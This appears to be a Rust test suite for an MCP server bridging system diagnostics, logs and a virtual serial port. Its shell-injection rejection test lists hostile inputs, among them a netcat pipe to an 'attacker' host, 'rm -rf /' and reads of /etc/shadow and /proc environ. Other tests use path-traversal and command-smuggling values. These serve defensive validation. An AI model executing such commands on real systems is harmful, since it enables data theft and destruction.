//! Comprehensive unit and end-to-end integration tests for `mcp-sys-bridge`.

use std::collections::BTreeMap;
use std::error::Error;
use std::io::Cursor;
use std::time::Duration;

use axum::body::Body;
use axum::http::{Request, StatusCode};
use http_body_util::BodyExt;
use nix::fcntl::OFlag;
use nix::pty::{grantpt, posix_openpt, ptsname_r, unlockpt};
use serde_json::{json, Value};
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};
use tokio::net::{TcpListener, TcpStream};
use tower::ServiceExt;
use tracing_subscriber::layer::SubscriberExt;

use mcp_sys_bridge::diagnostics::{
    run_diagnostic, DiagnosticOutput, DiagnosticProbe, MAX_PROCESS_ENTRIES,
};
use mcp_sys_bridge::error::{
    BridgeError, JSONRPC_INTERNAL_ERROR, JSONRPC_INVALID_PARAMS, JSONRPC_INVALID_REQUEST,
    JSONRPC_METHOD_NOT_FOUND, JSONRPC_PARSE_ERROR,
};
use mcp_sys_bridge::logs::{LogLevel, LogQuery, LogRing, LogRingLayer, LogSnapshot};
use mcp_sys_bridge::protocol::{JsonRpcResponse, RequestId, MCP_PROTOCOL_VERSION};
use mcp_sys_bridge::serial::{SerialBridge, SerialTelemetry, SimulatedHardwareDevice};
use mcp_sys_bridge::server::McpServer;
use mcp_sys_bridge::transport::http::build_router;
use mcp_sys_bridge::transport::stdio::serve_stdio;

type TestResult = Result<(), Box<dyn Error>>;

fn make_test_server() -> Result<McpServer, BridgeError> {
    let logs = LogRing::new(128);
    let serial = SerialBridge::spawn_virtual(115_200, 1_000)?;
    Ok(McpServer::new(logs, serial))
}

async fn send_json(server: &McpServer, payload: &Value) -> Result<JsonRpcResponse, Box<dyn Error>> {
    let bytes = serde_json::to_vec(payload)?;
    server
        .handle_raw_message(&bytes)
        .await
        .ok_or_else(|| "expected JSON-RPC response, got None".into())
}

fn extract_tool_json(resp: &JsonRpcResponse) -> Result<(Value, bool), Box<dyn Error>> {
    let result = resp
        .result
        .as_ref()
        .ok_or("expected result object in JSON-RPC response")?;
    let is_error = result
        .get("isError")
        .and_then(Value::as_bool)
        .ok_or("missing isError field")?;
    let text = result
        .get("content")
        .and_then(Value::as_array)
        .and_then(|arr| arr.first())
        .and_then(|item| item.get("text"))
        .and_then(Value::as_str)
        .ok_or("missing content[0].text field")?;
    let parsed: Value = serde_json::from_str(text)?;
    Ok((parsed, is_error))
}

#[tokio::test]
async fn test_mcp_lifecycle_initialize_notification_and_ping() -> TestResult {
    let server = make_test_server()?;
    assert!(!server.is_initialized());

    let init_resp = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": {
                "protocolVersion": MCP_PROTOCOL_VERSION,
                "capabilities": {},
                "clientInfo": { "name": "test-client", "version": "1.0.0" }
            }
        }),
    )
    .await?;

    assert!(init_resp.error.is_none());
    assert_eq!(init_resp.id, Some(RequestId::Number(1)));
    let result = init_resp.result.ok_or("missing initialize result")?;
    assert_eq!(result["protocolVersion"], MCP_PROTOCOL_VERSION);
    assert_eq!(result["serverInfo"]["name"], "mcp-sys-bridge");

    // Notification must not produce any response.
    let notif_bytes = serde_json::to_vec(&json!({
        "jsonrpc": "2.0",
        "method": "notifications/initialized"
    }))?;
    assert!(server.handle_raw_message(&notif_bytes).await.is_none());
    assert!(server.is_initialized());

    let ping_resp = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": "ping-1",
            "method": "ping"
        }),
    )
    .await?;
    assert_eq!(ping_resp.id, Some(RequestId::String("ping-1".to_owned())));
    assert_eq!(ping_resp.result, Some(json!({})));
    Ok(())
}

#[tokio::test]
async fn test_malformed_json_returns_parse_error() -> TestResult {
    let server = make_test_server()?;
    let resp = server
        .handle_raw_message(b"{not-valid-json")
        .await
        .ok_or("expected parse error response")?;

    assert!(resp.result.is_none());
    assert!(resp.id.is_none());
    let err = resp.error.ok_or("expected JSON-RPC error object")?;
    assert_eq!(err.code, JSONRPC_PARSE_ERROR);
    Ok(())
}

#[tokio::test]
async fn test_missing_or_wrong_jsonrpc_version_returns_invalid_request() -> TestResult {
    let server = make_test_server()?;

    let missing_ver = send_json(&server, &json!({ "id": 10, "method": "ping" })).await?;
    let err = missing_ver.error.ok_or("expected error for missing jsonrpc")?;
    assert_eq!(err.code, JSONRPC_INVALID_REQUEST);
    assert_eq!(missing_ver.id, Some(RequestId::Number(10)));

    let wrong_ver = send_json(
        &server,
        &json!({ "jsonrpc": "1.0", "id": 11, "method": "ping" }),
    )
    .await?;
    let err = wrong_ver.error.ok_or("expected error for wrong jsonrpc")?;
    assert_eq!(err.code, JSONRPC_INVALID_REQUEST);

    let empty_method = send_json(
        &server,
        &json!({ "jsonrpc": "2.0", "id": 12, "method": "   " }),
    )
    .await?;
    let err = empty_method.error.ok_or("expected error for empty method")?;
    assert_eq!(err.code, JSONRPC_INVALID_REQUEST);
    Ok(())
}

#[tokio::test]
async fn test_unknown_method_and_unknown_tool_return_method_not_found() -> TestResult {
    let server = make_test_server()?;

    let unknown_method = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 20,
            "method": "nonexistent/rpc"
        }),
    )
    .await?;
    let err = unknown_method.error.ok_or("expected method-not-found error")?;
    assert_eq!(err.code, JSONRPC_METHOD_NOT_FOUND);

    let unknown_tool = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 21,
            "method": "tools/call",
            "params": {
                "name": "exec_shell",
                "arguments": { "cmd": "id" }
            }
        }),
    )
    .await?;
    let err = unknown_tool.error.ok_or("expected unknown tool error")?;
    assert_eq!(err.code, JSONRPC_METHOD_NOT_FOUND);
    Ok(())
}

#[tokio::test]
async fn test_invalid_params_rejected_across_endpoints() -> TestResult {
    let server = make_test_server()?;

    let missing_params = send_json(
        &server,
        &json!({ "jsonrpc": "2.0", "id": 30, "method": "tools/call" }),
    )
    .await?;
    assert_eq!(
        missing_params.error.as_ref().map(|e| e.code),
        Some(JSONRPC_INVALID_PARAMS)
    );

    let bad_level = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 31,
            "method": "tools/call",
            "params": {
                "name": "read_logs",
                "arguments": { "level": "catastrophic" }
            }
        }),
    )
    .await?;
    assert_eq!(
        bad_level.error.as_ref().map(|e| e.code),
        Some(JSONRPC_INVALID_PARAMS)
    );

    let bad_uri = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 32,
            "method": "resources/read",
            "params": { "uri": "file:///etc/passwd" }
        }),
    )
    .await?;
    assert_eq!(
        bad_uri.error.as_ref().map(|e| e.code),
        Some(JSONRPC_INVALID_PARAMS)
    );

    let extra_field = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 33,
            "method": "tools/call",
            "params": {
                "name": "sys_diagnostics",
                "arguments": { "probe": "uptime", "shell": "/bin/sh" }
            }
        }),
    )
    .await?;
    assert_eq!(
        extra_field.error.as_ref().map(|e| e.code),
        Some(JSONRPC_INVALID_PARAMS)
    );
    Ok(())
}

#[tokio::test]
async fn test_disallowed_diagnostic_commands_and_shell_injection_rejected() -> TestResult {
    let server = make_test_server()?;
    let malicious_inputs = [
        "uptime; cat /etc/passwd",
        "$(whoami)",
        "`id`",
        "uptime | nc attacker 4444",
        "host && rm -rf /",
        "../../etc/shadow",
        "uptime\nid",
        "cat /proc/1/environ",
        "sh",
        "",
    ];

    for (idx, payload) in malicious_inputs.iter().enumerate() {
        let resp = send_json(
            &server,
            &json!({
                "jsonrpc": "2.0",
                "id": (idx as i64) + 100,
                "method": "tools/call",
                "params": {
                    "name": "sys_diagnostics",
                    "arguments": { "probe": payload }
                }
            }),
        )
        .await?;

        let err = resp
            .error
            .ok_or_else(|| format!("expected rejection for malicious probe '{payload}'"))?;
        assert_eq!(err.code, JSONRPC_INVALID_PARAMS);
    }
    Ok(())
}

#[tokio::test]
async fn test_allowlisted_diagnostics_probes_return_bounded_safe_data() -> TestResult {
    let server = make_test_server()?;
    for &probe in DiagnosticProbe::allowlist() {
        let resp = send_json(
            &server,
            &json!({
                "jsonrpc": "2.0",
                "id": probe,
                "method": "tools/call",
                "params": {
                    "name": "sys_diagnostics",
                    "arguments": { "probe": probe }
                }
            }),
        )
        .await?;
        let (parsed, is_error) = extract_tool_json(&resp)?;
        assert!(!is_error);
        assert_eq!(parsed["probe"], probe);
    }

    let procs = run_diagnostic("processes")?;
    let DiagnosticOutput::Processes(report) = procs else {
        return Err("expected Processes output".into());
    };
    assert!(report.returned <= MAX_PROCESS_ENTRIES);
    assert!(report.total_observed >= report.returned);
    Ok(())
}

#[test]
fn test_log_ring_buffer_overflow_wrap_around_and_eviction_metrics() {
    let ring = LogRing::new(4);

    for seq in 1..=10u64 {
        let mut fields = BTreeMap::new();
        fields.insert("iteration".to_owned(), seq.to_string());
        let entry = ring.push(LogLevel::Info, "test::ring", format!("msg-{seq}"), fields);
        assert_eq!(entry.seq, seq);
    }

    let snapshot = ring.query(&LogQuery::default());
    assert_eq!(snapshot.capacity, 4);
    assert_eq!(snapshot.retained, 4);
    assert_eq!(snapshot.evicted_total, 6);
    assert_eq!(snapshot.latest_seq, 10);

    let seqs: Vec<u64> = snapshot.entries.iter().map(|e| e.seq).collect();
    assert_eq!(seqs, vec![7, 8, 9, 10]);
}

#[tokio::test]
async fn test_log_ring_filtering_tracing_layer_and_broadcast() -> TestResult {
    let ring = LogRing::new(32);
    let mut rx = ring.subscribe();

    let subscriber = tracing_subscriber::registry().with(LogRingLayer::new(ring.clone()));
    tracing::subscriber::with_default(subscriber, || {
        tracing::debug!(target: "mcp::serial", frame = 1u64, "serial debug trace");
        tracing::warn!(target: "mcp::serial", code = "TIMEOUT", "serial read timed out");
        tracing::error!(target: "mcp::diagnostics", "probe read failure");
    });

    let first_live = tokio::time::timeout(Duration::from_secs(1), rx.recv()).await??;
    assert_eq!(first_live.level, LogLevel::Debug);
    assert_eq!(first_live.component, "mcp::serial");

    let filtered = ring.query(&LogQuery {
        min_level: Some(LogLevel::Warn),
        component: Some("SERIAL".to_owned()),
        since_seq: Some(1),
        limit: Some(10),
    });
    assert_eq!(filtered.entries.len(), 1);
    assert_eq!(filtered.entries[0].level, LogLevel::Warn);
    assert_eq!(
        filtered.entries[0].fields.get("code").map(String::as_str),
        Some("TIMEOUT")
    );
    Ok(())
}

#[tokio::test]
async fn test_tools_list_and_resources_list_and_read() -> TestResult {
    let server = make_test_server()?;
    server
        .logs()
        .push(LogLevel::Info, "test::setup", "booted", BTreeMap::new());

    let tools_resp = send_json(
        &server,
        &json!({ "jsonrpc": "2.0", "id": 1, "method": "tools/list" }),
    )
    .await?;
    let tools = tools_resp
        .result
        .as_ref()
        .and_then(|v| v["tools"].as_array())
        .ok_or("expected tools array")?;
    let tool_names: Vec<&str> = tools.iter().filter_map(|t| t["name"].as_str()).collect();
    assert!(tool_names.contains(&"sys_diagnostics"));
    assert!(tool_names.contains(&"read_logs"));
    assert!(tool_names.contains(&"serial_send"));
    assert!(tool_names.contains(&"serial_status"));
    assert!(tool_names.contains(&"serial_list"));

    let res_list = send_json(
        &server,
        &json!({ "jsonrpc": "2.0", "id": 2, "method": "resources/list" }),
    )
    .await?;
    let resources = res_list
        .result
        .as_ref()
        .and_then(|v| v["resources"].as_array())
        .ok_or("expected resources array")?;
    let uris: Vec<&str> = resources.iter().filter_map(|r| r["uri"].as_str()).collect();
    assert!(uris.contains(&"logs://recent"));
    assert!(uris.contains(&"serial://telemetry"));

    let logs_read = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "resources/read",
            "params": { "uri": "logs://recent" }
        }),
    )
    .await?;
    let logs_text = logs_read
        .result
        .as_ref()
        .and_then(|v| v["contents"][0]["text"].as_str())
        .ok_or("missing logs://recent text")?;
    let snapshot: LogSnapshot = serde_json::from_str(logs_text)?;
    assert!(snapshot.retained >= 1);

    let serial_read = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 4,
            "method": "resources/read",
            "params": { "uri": "serial://telemetry" }
        }),
    )
    .await?;
    let telemetry_text = serial_read
        .result
        .as_ref()
        .and_then(|v| v["contents"][0]["text"].as_str())
        .ok_or("missing serial://telemetry text")?;
    let telemetry: SerialTelemetry = serde_json::from_str(telemetry_text)?;
    let expected_fw = SimulatedHardwareDevice::FIRMWARE_VERSION;
    assert_eq!(telemetry.firmware, expected_fw);
    assert!(telemetry.device_path.starts_with("/dev/pts/"));
    Ok(())
}

#[tokio::test]
async fn test_pty_virtual_serial_full_command_roundtrip() -> TestResult {
    let server = make_test_server()?;

    let ping = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": { "name": "serial_send", "arguments": { "command": "PING" } }
        }),
    )
    .await?;
    let (ping_data, is_err) = extract_tool_json(&ping)?;
    assert!(!is_err);
    assert_eq!(ping_data["response"], "PONG");
    assert_eq!(ping_data["device_ok"], true);

    let led_on = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": { "name": "serial_send", "arguments": { "command": "LED ON" } }
        }),
    )
    .await?;
    let (led_data, is_err) = extract_tool_json(&led_on)?;
    assert!(!is_err);
    assert_eq!(led_data["response"], "OK LED=ON");

    let status_cmd = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": { "name": "serial_send", "arguments": { "command": "STATUS?" } }
        }),
    )
    .await?;
    let (status_data, is_err) = extract_tool_json(&status_cmd)?;
    assert!(!is_err);
    let raw_status = status_data["response"].as_str().ok_or("missing response")?;
    assert!(raw_status.contains("LED=ON"));

    let temp_cmd = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": { "name": "serial_send", "arguments": { "command": "TEMP?" } }
        }),
    )
    .await?;
    let (temp_data, is_err) = extract_tool_json(&temp_cmd)?;
    assert!(!is_err);
    let raw_temp = temp_data["response"].as_str().ok_or("missing temp response")?;
    assert!(raw_temp.starts_with("TEMP="));
    assert!(raw_temp.ends_with('C'));

    let bridge_status = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 5,
            "method": "tools/call",
            "params": { "name": "serial_status", "arguments": {} }
        }),
    )
    .await?;
    let (bs_data, is_err) = extract_tool_json(&bridge_status)?;
    assert!(!is_err);
    assert_eq!(bs_data["mode"], "virtual_pty");
    assert_eq!(bs_data["tx_frames"], 4);
    assert_eq!(bs_data["rx_frames"], 4);

    let list_resp = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 6,
            "method": "tools/call",
            "params": { "name": "serial_list", "arguments": {} }
        }),
    )
    .await?;
    let (list_data, is_err) = extract_tool_json(&list_resp)?;
    assert!(!is_err);
    let ports = list_data["ports"].as_array().ok_or("missing ports array")?;
    let has_virtual_pty = ports
        .iter()
        .any(|p| p["active"] == true && p["kind"] == "virtual_pty");
    assert!(has_virtual_pty);
    Ok(())
}

#[tokio::test]
async fn test_pty_malformed_unknown_command_and_frame_smuggling_rejection() -> TestResult {
    let server = make_test_server()?;

    let unknown_cmd = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {
                "name": "serial_send",
                "arguments": { "command": "EXPLODE_NOW" }
            }
        }),
    )
    .await?;
    let (data, is_err) = extract_tool_json(&unknown_cmd)?;
    assert!(is_err);
    assert_eq!(data["device_ok"], false);
    assert_eq!(data["response"], "ERR UNKNOWN_CMD");

    // Smuggled newline inside a single command must be rejected with -32602.
    let smuggled = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "serial_send",
                "arguments": { "command": "PING\nLED ON" }
            }
        }),
    )
    .await?;
    assert_eq!(
        smuggled.error.as_ref().map(|e| e.code),
        Some(JSONRPC_INVALID_PARAMS)
    );

    // Path traversal on external hardware serial device path must be rejected.
    let bad_path = SerialBridge::connect_device("/dev/pts/../../etc/passwd", 115_200, 500);
    assert!(matches!(bad_path, Err(BridgeError::InvalidParams(_))));
    Ok(())
}

#[tokio::test]
async fn test_pty_serial_timeout_handling_with_silent_peer() -> TestResult {
    // Allocate a genuine Linux PTY pair without attaching any responder on the master side.
    let _master = posix_openpt(OFlag::O_RDWR | OFlag::O_NOCTTY | OFlag::O_CLOEXEC)?;
    grantpt(&_master)?;
    unlockpt(&_master)?;
    let slave_path = ptsname_r(&_master)?;

    let silent_bridge = SerialBridge::connect_device(&slave_path, 115_200, 120)?;
    let server = McpServer::new(LogRing::new(32), silent_bridge.clone());

    let resp = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 77,
            "method": "tools/call",
            "params": {
                "name": "serial_send",
                "arguments": { "command": "PING", "timeout_ms": 120 }
            }
        }),
    )
    .await?;

    let err = resp.error.ok_or("expected timeout JSON-RPC error")?;
    assert_eq!(err.code, JSONRPC_INTERNAL_ERROR);
    assert!(err.message.contains("timed out"));

    let status = silent_bridge.status();
    assert_eq!(status.timeout_count, 1);
    assert_eq!(status.error_count, 1);
    Ok(())
}

#[tokio::test]
async fn test_stdio_transport_roundtrip_notifications_and_oversized_rejection() -> TestResult {
    let server = make_test_server()?.with_max_message_bytes(256);

    let oversized = format!(
        "{{\"jsonrpc\":\"2.0\",\"id\":99,\"method\":\"ping\",\"params\":\"{}\"}}",
        "x".repeat(400)
    );
    let input = format!(
        "\n\
         {{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"ping\"}}\n\
         {{\"jsonrpc\":\"2.0\",\"method\":\"notifications/initialized\"}}\n\
         {oversized}\n\
         {{broken-json\n\
         {{\"jsonrpc\":\"2.0\",\"id\":2,\"method\":\"ping\"}}\n"
    );

    let reader = Cursor::new(input.into_bytes());
    let mut output = Vec::new();
    serve_stdio(server.clone(), reader, &mut output).await?;

    assert!(server.is_initialized());
    let output_str = String::from_utf8(output)?;
    let lines: Vec<&str> = output_str.lines().collect();

    // Expect exactly 4 responses: id=1, oversized (-32600), parse error (-32700), id=2.
    // The notification produces zero lines on stdout.
    assert_eq!(lines.len(), 4);

    let r0: JsonRpcResponse = serde_json::from_str(lines[0])?;
    assert_eq!(r0.id, Some(RequestId::Number(1)));
    assert_eq!(r0.result, Some(json!({})));

    let r1: JsonRpcResponse = serde_json::from_str(lines[1])?;
    assert_eq!(
        r1.error.as_ref().map(|e| e.code),
        Some(JSONRPC_INVALID_REQUEST)
    );

    let r2: JsonRpcResponse = serde_json::from_str(lines[2])?;
    let parse_code = r2.error.as_ref().map(|e| e.code);
    assert_eq!(parse_code, Some(JSONRPC_PARSE_ERROR));

    let r3: JsonRpcResponse = serde_json::from_str(lines[3])?;
    assert_eq!(r3.id, Some(RequestId::Number(2)));
    assert_eq!(r3.result, Some(json!({})));
    Ok(())
}

#[tokio::test]
async fn test_http_health_stateless_rpc_and_oversized_body_rejection() -> TestResult {
    let server = make_test_server()?.with_max_message_bytes(256);
    let app = build_router(server);

    // Health check.
    let health_res = app
        .clone()
        .oneshot(Request::builder().uri("/health").body(Body::empty())?)
        .await?;
    assert_eq!(health_res.status(), StatusCode::OK);
    let health_bytes = health_res.into_body().collect().await?.to_bytes();
    let health_json: Value = serde_json::from_slice(&health_bytes)?;
    assert_eq!(health_json["status"], "ok");

    // Stateless JSON-RPC POST /messages.
    let rpc_body = serde_json::to_vec(&json!({
        "jsonrpc": "2.0",
        "id": 5,
        "method": "tools/call",
        "params": { "name": "serial_send", "arguments": { "command": "PING" } }
    }))?;
    let rpc_res = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/messages")
                .header("content-type", "application/json")
                .body(Body::from(rpc_body))?,
        )
        .await?;
    assert_eq!(rpc_res.status(), StatusCode::OK);
    let rpc_bytes = rpc_res.into_body().collect().await?.to_bytes();
    let rpc_resp: JsonRpcResponse = serde_json::from_slice(&rpc_bytes)?;
    let (data, is_err) = extract_tool_json(&rpc_resp)?;
    assert!(!is_err);
    assert_eq!(data["response"], "PONG");

    // Unknown SSE session_id returns 404.
    let unknown_sid = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/messages?session_id=does-not-exist")
                .header("content-type", "application/json")
                .body(Body::from(r#"{"jsonrpc":"2.0","id":6,"method":"ping"}"#))?,
        )
        .await?;
    assert_eq!(unknown_sid.status(), StatusCode::NOT_FOUND);

    // Oversized body returns 413 with JSON-RPC -32600 payload.
    let big_body = format!(
        "{{\"jsonrpc\":\"2.0\",\"id\":7,\"method\":\"ping\",\"params\":\"{}\"}}",
        "z".repeat(400)
    );
    let big_res = app
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/messages")
                .header("content-type", "application/json")
                .body(Body::from(big_body))?,
        )
        .await?;
    assert_eq!(big_res.status(), StatusCode::PAYLOAD_TOO_LARGE);
    let big_bytes = big_res.into_body().collect().await?.to_bytes();
    let big_resp: JsonRpcResponse = serde_json::from_slice(&big_bytes)?;
    assert_eq!(
        big_resp.error.as_ref().map(|e| e.code),
        Some(JSONRPC_INVALID_REQUEST)
    );
    Ok(())
}

#[tokio::test]
async fn test_http_sse_session_and_live_log_stream_roundtrip() -> TestResult {
    let server = make_test_server()?;
    let logs = server.logs().clone();
    let app = build_router(server);

    let listener = TcpListener::bind("127.0.0.1:0").await?;
    let addr = listener.local_addr()?;
    let server_task = tokio::spawn(async move {
        let _ = axum::serve(listener, app).await;
    });

    // Connect raw HTTP/1.1 client to GET /sse and read initial endpoint event.
    let mut sse_stream = TcpStream::connect(addr).await?;
    sse_stream
        .write_all(
            format!("GET /sse HTTP/1.1\r\nHost: {addr}\r\nAccept: text/event-stream\r\n\r\n")
                .as_bytes(),
        )
        .await?;

    let mut sse_reader = BufReader::new(sse_stream);
    let mut endpoint_uri = String::new();
    let read_timeout = Duration::from_secs(2);
    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while tokio::time::Instant::now() < deadline {
        let mut line = String::new();
        let read_fut = sse_reader.read_line(&mut line);
        let n = tokio::time::timeout(read_timeout, read_fut).await??;
        if n == 0 {
            break;
        }
        if let Some(data) = line.strip_prefix("data:") {
            let candidate = data.trim();
            if candidate.starts_with("/messages?session_id=") {
                endpoint_uri = candidate.to_owned();
                break;
            }
        }
    }
    assert!(
        endpoint_uri.starts_with("/messages?session_id="),
        "failed to receive SSE endpoint event"
    );

    // POST a JSON-RPC serial_send command to the session endpoint.
    let body = serde_json::to_string(&json!({
        "jsonrpc": "2.0",
        "id": 42,
        "method": "tools/call",
        "params": { "name": "serial_send", "arguments": { "command": "PING" } }
    }))?;
    let mut post_stream = TcpStream::connect(addr).await?;
    let http_post = format!(
        "POST {endpoint_uri} HTTP/1.1\r\n\
         Host: {addr}\r\n\
         Content-Type: application/json\r\n\
         Content-Length: {}\r\n\
         Connection: close\r\n\r\n\
         {body}",
        body.len()
    );
    post_stream.write_all(http_post.as_bytes()).await?;
    let mut post_reader = BufReader::new(post_stream);
    let mut status_line = String::new();
    post_reader.read_line(&mut status_line).await?;
    assert!(status_line.contains("202 Accepted"));

    // Read the JSON-RPC response delivered asynchronously over the SSE stream.
    let mut sse_message_json = String::new();
    let msg_deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while tokio::time::Instant::now() < msg_deadline {
        let mut line = String::new();
        let read_fut = sse_reader.read_line(&mut line);
        let n = tokio::time::timeout(read_timeout, read_fut).await??;
        if n == 0 {
            break;
        }
        if let Some(data) = line.strip_prefix("data:") {
            let trimmed = data.trim();
            if trimmed.starts_with('{') {
                sse_message_json = trimmed.to_owned();
                break;
            }
        }
    }
    let delivered: JsonRpcResponse = serde_json::from_str(&sse_message_json)?;
    assert_eq!(delivered.id, Some(RequestId::Number(42)));
    let (data, is_err) = extract_tool_json(&delivered)?;
    assert!(!is_err);
    assert_eq!(data["response"], "PONG");

    // Verify GET /logs/stream emits live structured log events over SSE.
    let mut log_stream = TcpStream::connect(addr).await?;
    log_stream
        .write_all(
            format!(
                "GET /logs/stream HTTP/1.1\r\nHost: {addr}\r\nAccept: text/event-stream\r\n\r\n"
            )
            .as_bytes(),
        )
        .await?;
    let mut log_reader = BufReader::new(log_stream);
    loop {
        let mut header_line = String::new();
        log_reader.read_line(&mut header_line).await?;
        if header_line == "\r\n" || header_line.is_empty() {
            break;
        }
    }

    logs.push(
        LogLevel::Warn,
        "test::sse_logs",
        "thermal threshold crossed",
        BTreeMap::new(),
    );

    let mut received_log_payload = String::new();
    let log_deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while tokio::time::Instant::now() < log_deadline {
        let mut line = String::new();
        let read_fut = log_reader.read_line(&mut line);
        let n = tokio::time::timeout(read_timeout, read_fut).await??;
        if n == 0 {
            break;
        }
        if let Some(data) = line.strip_prefix("data:") {
            let trimmed = data.trim();
            if trimmed.contains("thermal threshold crossed") {
                received_log_payload = trimmed.to_owned();
                break;
            }
        }
    }
    let parsed_log: Value = serde_json::from_str(&received_log_payload)?;
    assert_eq!(parsed_log["component"], "test::sse_logs");
    assert_eq!(parsed_log["level"], "warn");

    server_task.abort();
    Ok(())
}

#[tokio::test]
async fn test_concurrent_clients_across_diagnostics_logs_and_pty_serial() -> TestResult {
    let server = make_test_server()?;
    let mut handles = Vec::new();

    for worker_id in 0..16i64 {
        let srv = server.clone();
        handles.push(tokio::spawn(async move {
            let serial_req = json!({
                "jsonrpc": "2.0",
                "id": worker_id * 10 + 1,
                "method": "tools/call",
                "params": {
                    "name": "serial_send",
                    "arguments": {
                        "command": if worker_id % 2 == 0 { "PING" } else { "TEMP?" }
                    }
                }
            });
            let serial_raw = send_json(&srv, &serial_req).await;
            let serial_resp = serial_raw.map_err(|e| e.to_string())?;
            assert_eq!(serial_resp.id, Some(RequestId::Number(worker_id * 10 + 1)));
            let (data, is_err) = extract_tool_json(&serial_resp).map_err(|e| e.to_string())?;
            assert!(!is_err);
            let raw = data["response"]
                .as_str()
                .ok_or_else(|| "missing serial response".to_owned())?;
            if worker_id % 2 == 0 {
                assert_eq!(raw, "PONG");
            } else {
                assert!(raw.starts_with("TEMP="));
            }

            let diag_req = json!({
                "jsonrpc": "2.0",
                "id": worker_id * 10 + 2,
                "method": "tools/call",
                "params": {
                    "name": "sys_diagnostics",
                    "arguments": { "probe": "host" }
                }
            });
            let diag_raw = send_json(&srv, &diag_req).await;
            let diag_resp = diag_raw.map_err(|e| e.to_string())?;
            assert_eq!(diag_resp.id, Some(RequestId::Number(worker_id * 10 + 2)));
            let (diag_data, diag_err) = extract_tool_json(&diag_resp).map_err(|e| e.to_string())?;
            assert!(!diag_err);
            assert_eq!(diag_data["probe"], "host");

            srv.logs().push(
                LogLevel::Info,
                "test::concurrency",
                format!("worker-{worker_id}-ok"),
                BTreeMap::new(),
            );
            Ok::<(), String>(())
        }));
    }

    for handle in handles {
        let task_outcome = handle.await?;
        assert!(task_outcome.is_ok());
    }

    let snapshot = server.logs().query(&LogQuery {
        component: Some("test::concurrency".to_owned()),
        limit: Some(50),
        ..LogQuery::default()
    });
    assert_eq!(snapshot.entries.len(), 16);
    assert_eq!(server.serial().status().rx_frames, 16);
    Ok(())
}

#[test]
fn test_simulated_device_state_machine_reset_and_empty_cmd() {
    let mut device = SimulatedHardwareDevice::new();
    assert_eq!(device.handle_command("PING"), "PONG");
    assert_eq!(device.handle_command("LED ON"), "OK LED=ON");
    assert!(device.handle_command("STATUS?").contains("LED=ON"));
    assert_eq!(device.handle_command("   "), "ERR EMPTY_CMD");
    assert_eq!(device.handle_command("INVALID"), "ERR UNKNOWN_CMD");
    assert!(device.handle_command("STATUS?").contains("ERR=2"));

    assert_eq!(device.handle_command("RESET"), "OK RESET");
    let after_reset = device.handle_command("STATUS?");
    assert!(after_reset.contains("LED=OFF"));
    assert!(after_reset.contains("ERR=0"));
}

#[tokio::test]
async fn test_read_logs_tool_filters_and_cursor_over_jsonrpc() -> TestResult {
    let server = make_test_server()?;
    let logs = server.logs();
    let empty = BTreeMap::new;
    logs.push(LogLevel::Debug, "sub::alpha", "debug entry", empty());
    logs.push(LogLevel::Warn, "sub::beta", "beta warning", empty());
    logs.push(LogLevel::Error, "sub::beta", "beta error", empty());

    let resp = send_json(
        &server,
        &json!({
            "jsonrpc": "2.0",
            "id": 201,
            "method": "tools/call",
            "params": {
                "name": "read_logs",
                "arguments": {
                    "level": "warn",
                    "component": "beta",
                    "limit": 10
                }
            }
        }),
    )
    .await?;
    let (data, is_err) = extract_tool_json(&resp)?;
    assert!(!is_err);
    let entries = data["entries"].as_array().ok_or("missing entries array")?;
    assert_eq!(entries.len(), 2);
    assert_eq!(entries[0]["message"], "beta warning");
    assert_eq!(entries[1]["message"], "beta error");
    Ok(())
}

#[tokio::test]
async fn test_oversized_direct_message_returns_invalid_request() -> TestResult {
    let server = make_test_server()?.with_max_message_bytes(128);
    let big = vec![b' '; 200];
    let resp = server
        .handle_raw_message(&big)
        .await
        .ok_or("expected error response for oversized payload")?;
    assert_eq!(
        resp.error.as_ref().map(|e| e.code),
        Some(JSONRPC_INVALID_REQUEST)
    );
    Ok(())
}

#[test]
fn test_env_summary_strictly_redacts_non_allowlisted_variables() -> TestResult {
    let output = run_diagnostic("env_summary")?;
    let DiagnosticOutput::EnvSummary(summary) = output else {
        return Err("expected EnvSummary output".into());
    };
    let allowed = [
        "HOSTNAME",
        "LANG",
        "PWD",
        "RUST_LOG",
        "SHELL",
        "TERM",
        "USER",
    ];
    for key in summary.allowlisted_vars.keys() {
        assert!(
            allowed.contains(&key.as_str()),
            "unexpected env key leaked: {key}"
        );
    }
    Ok(())
}
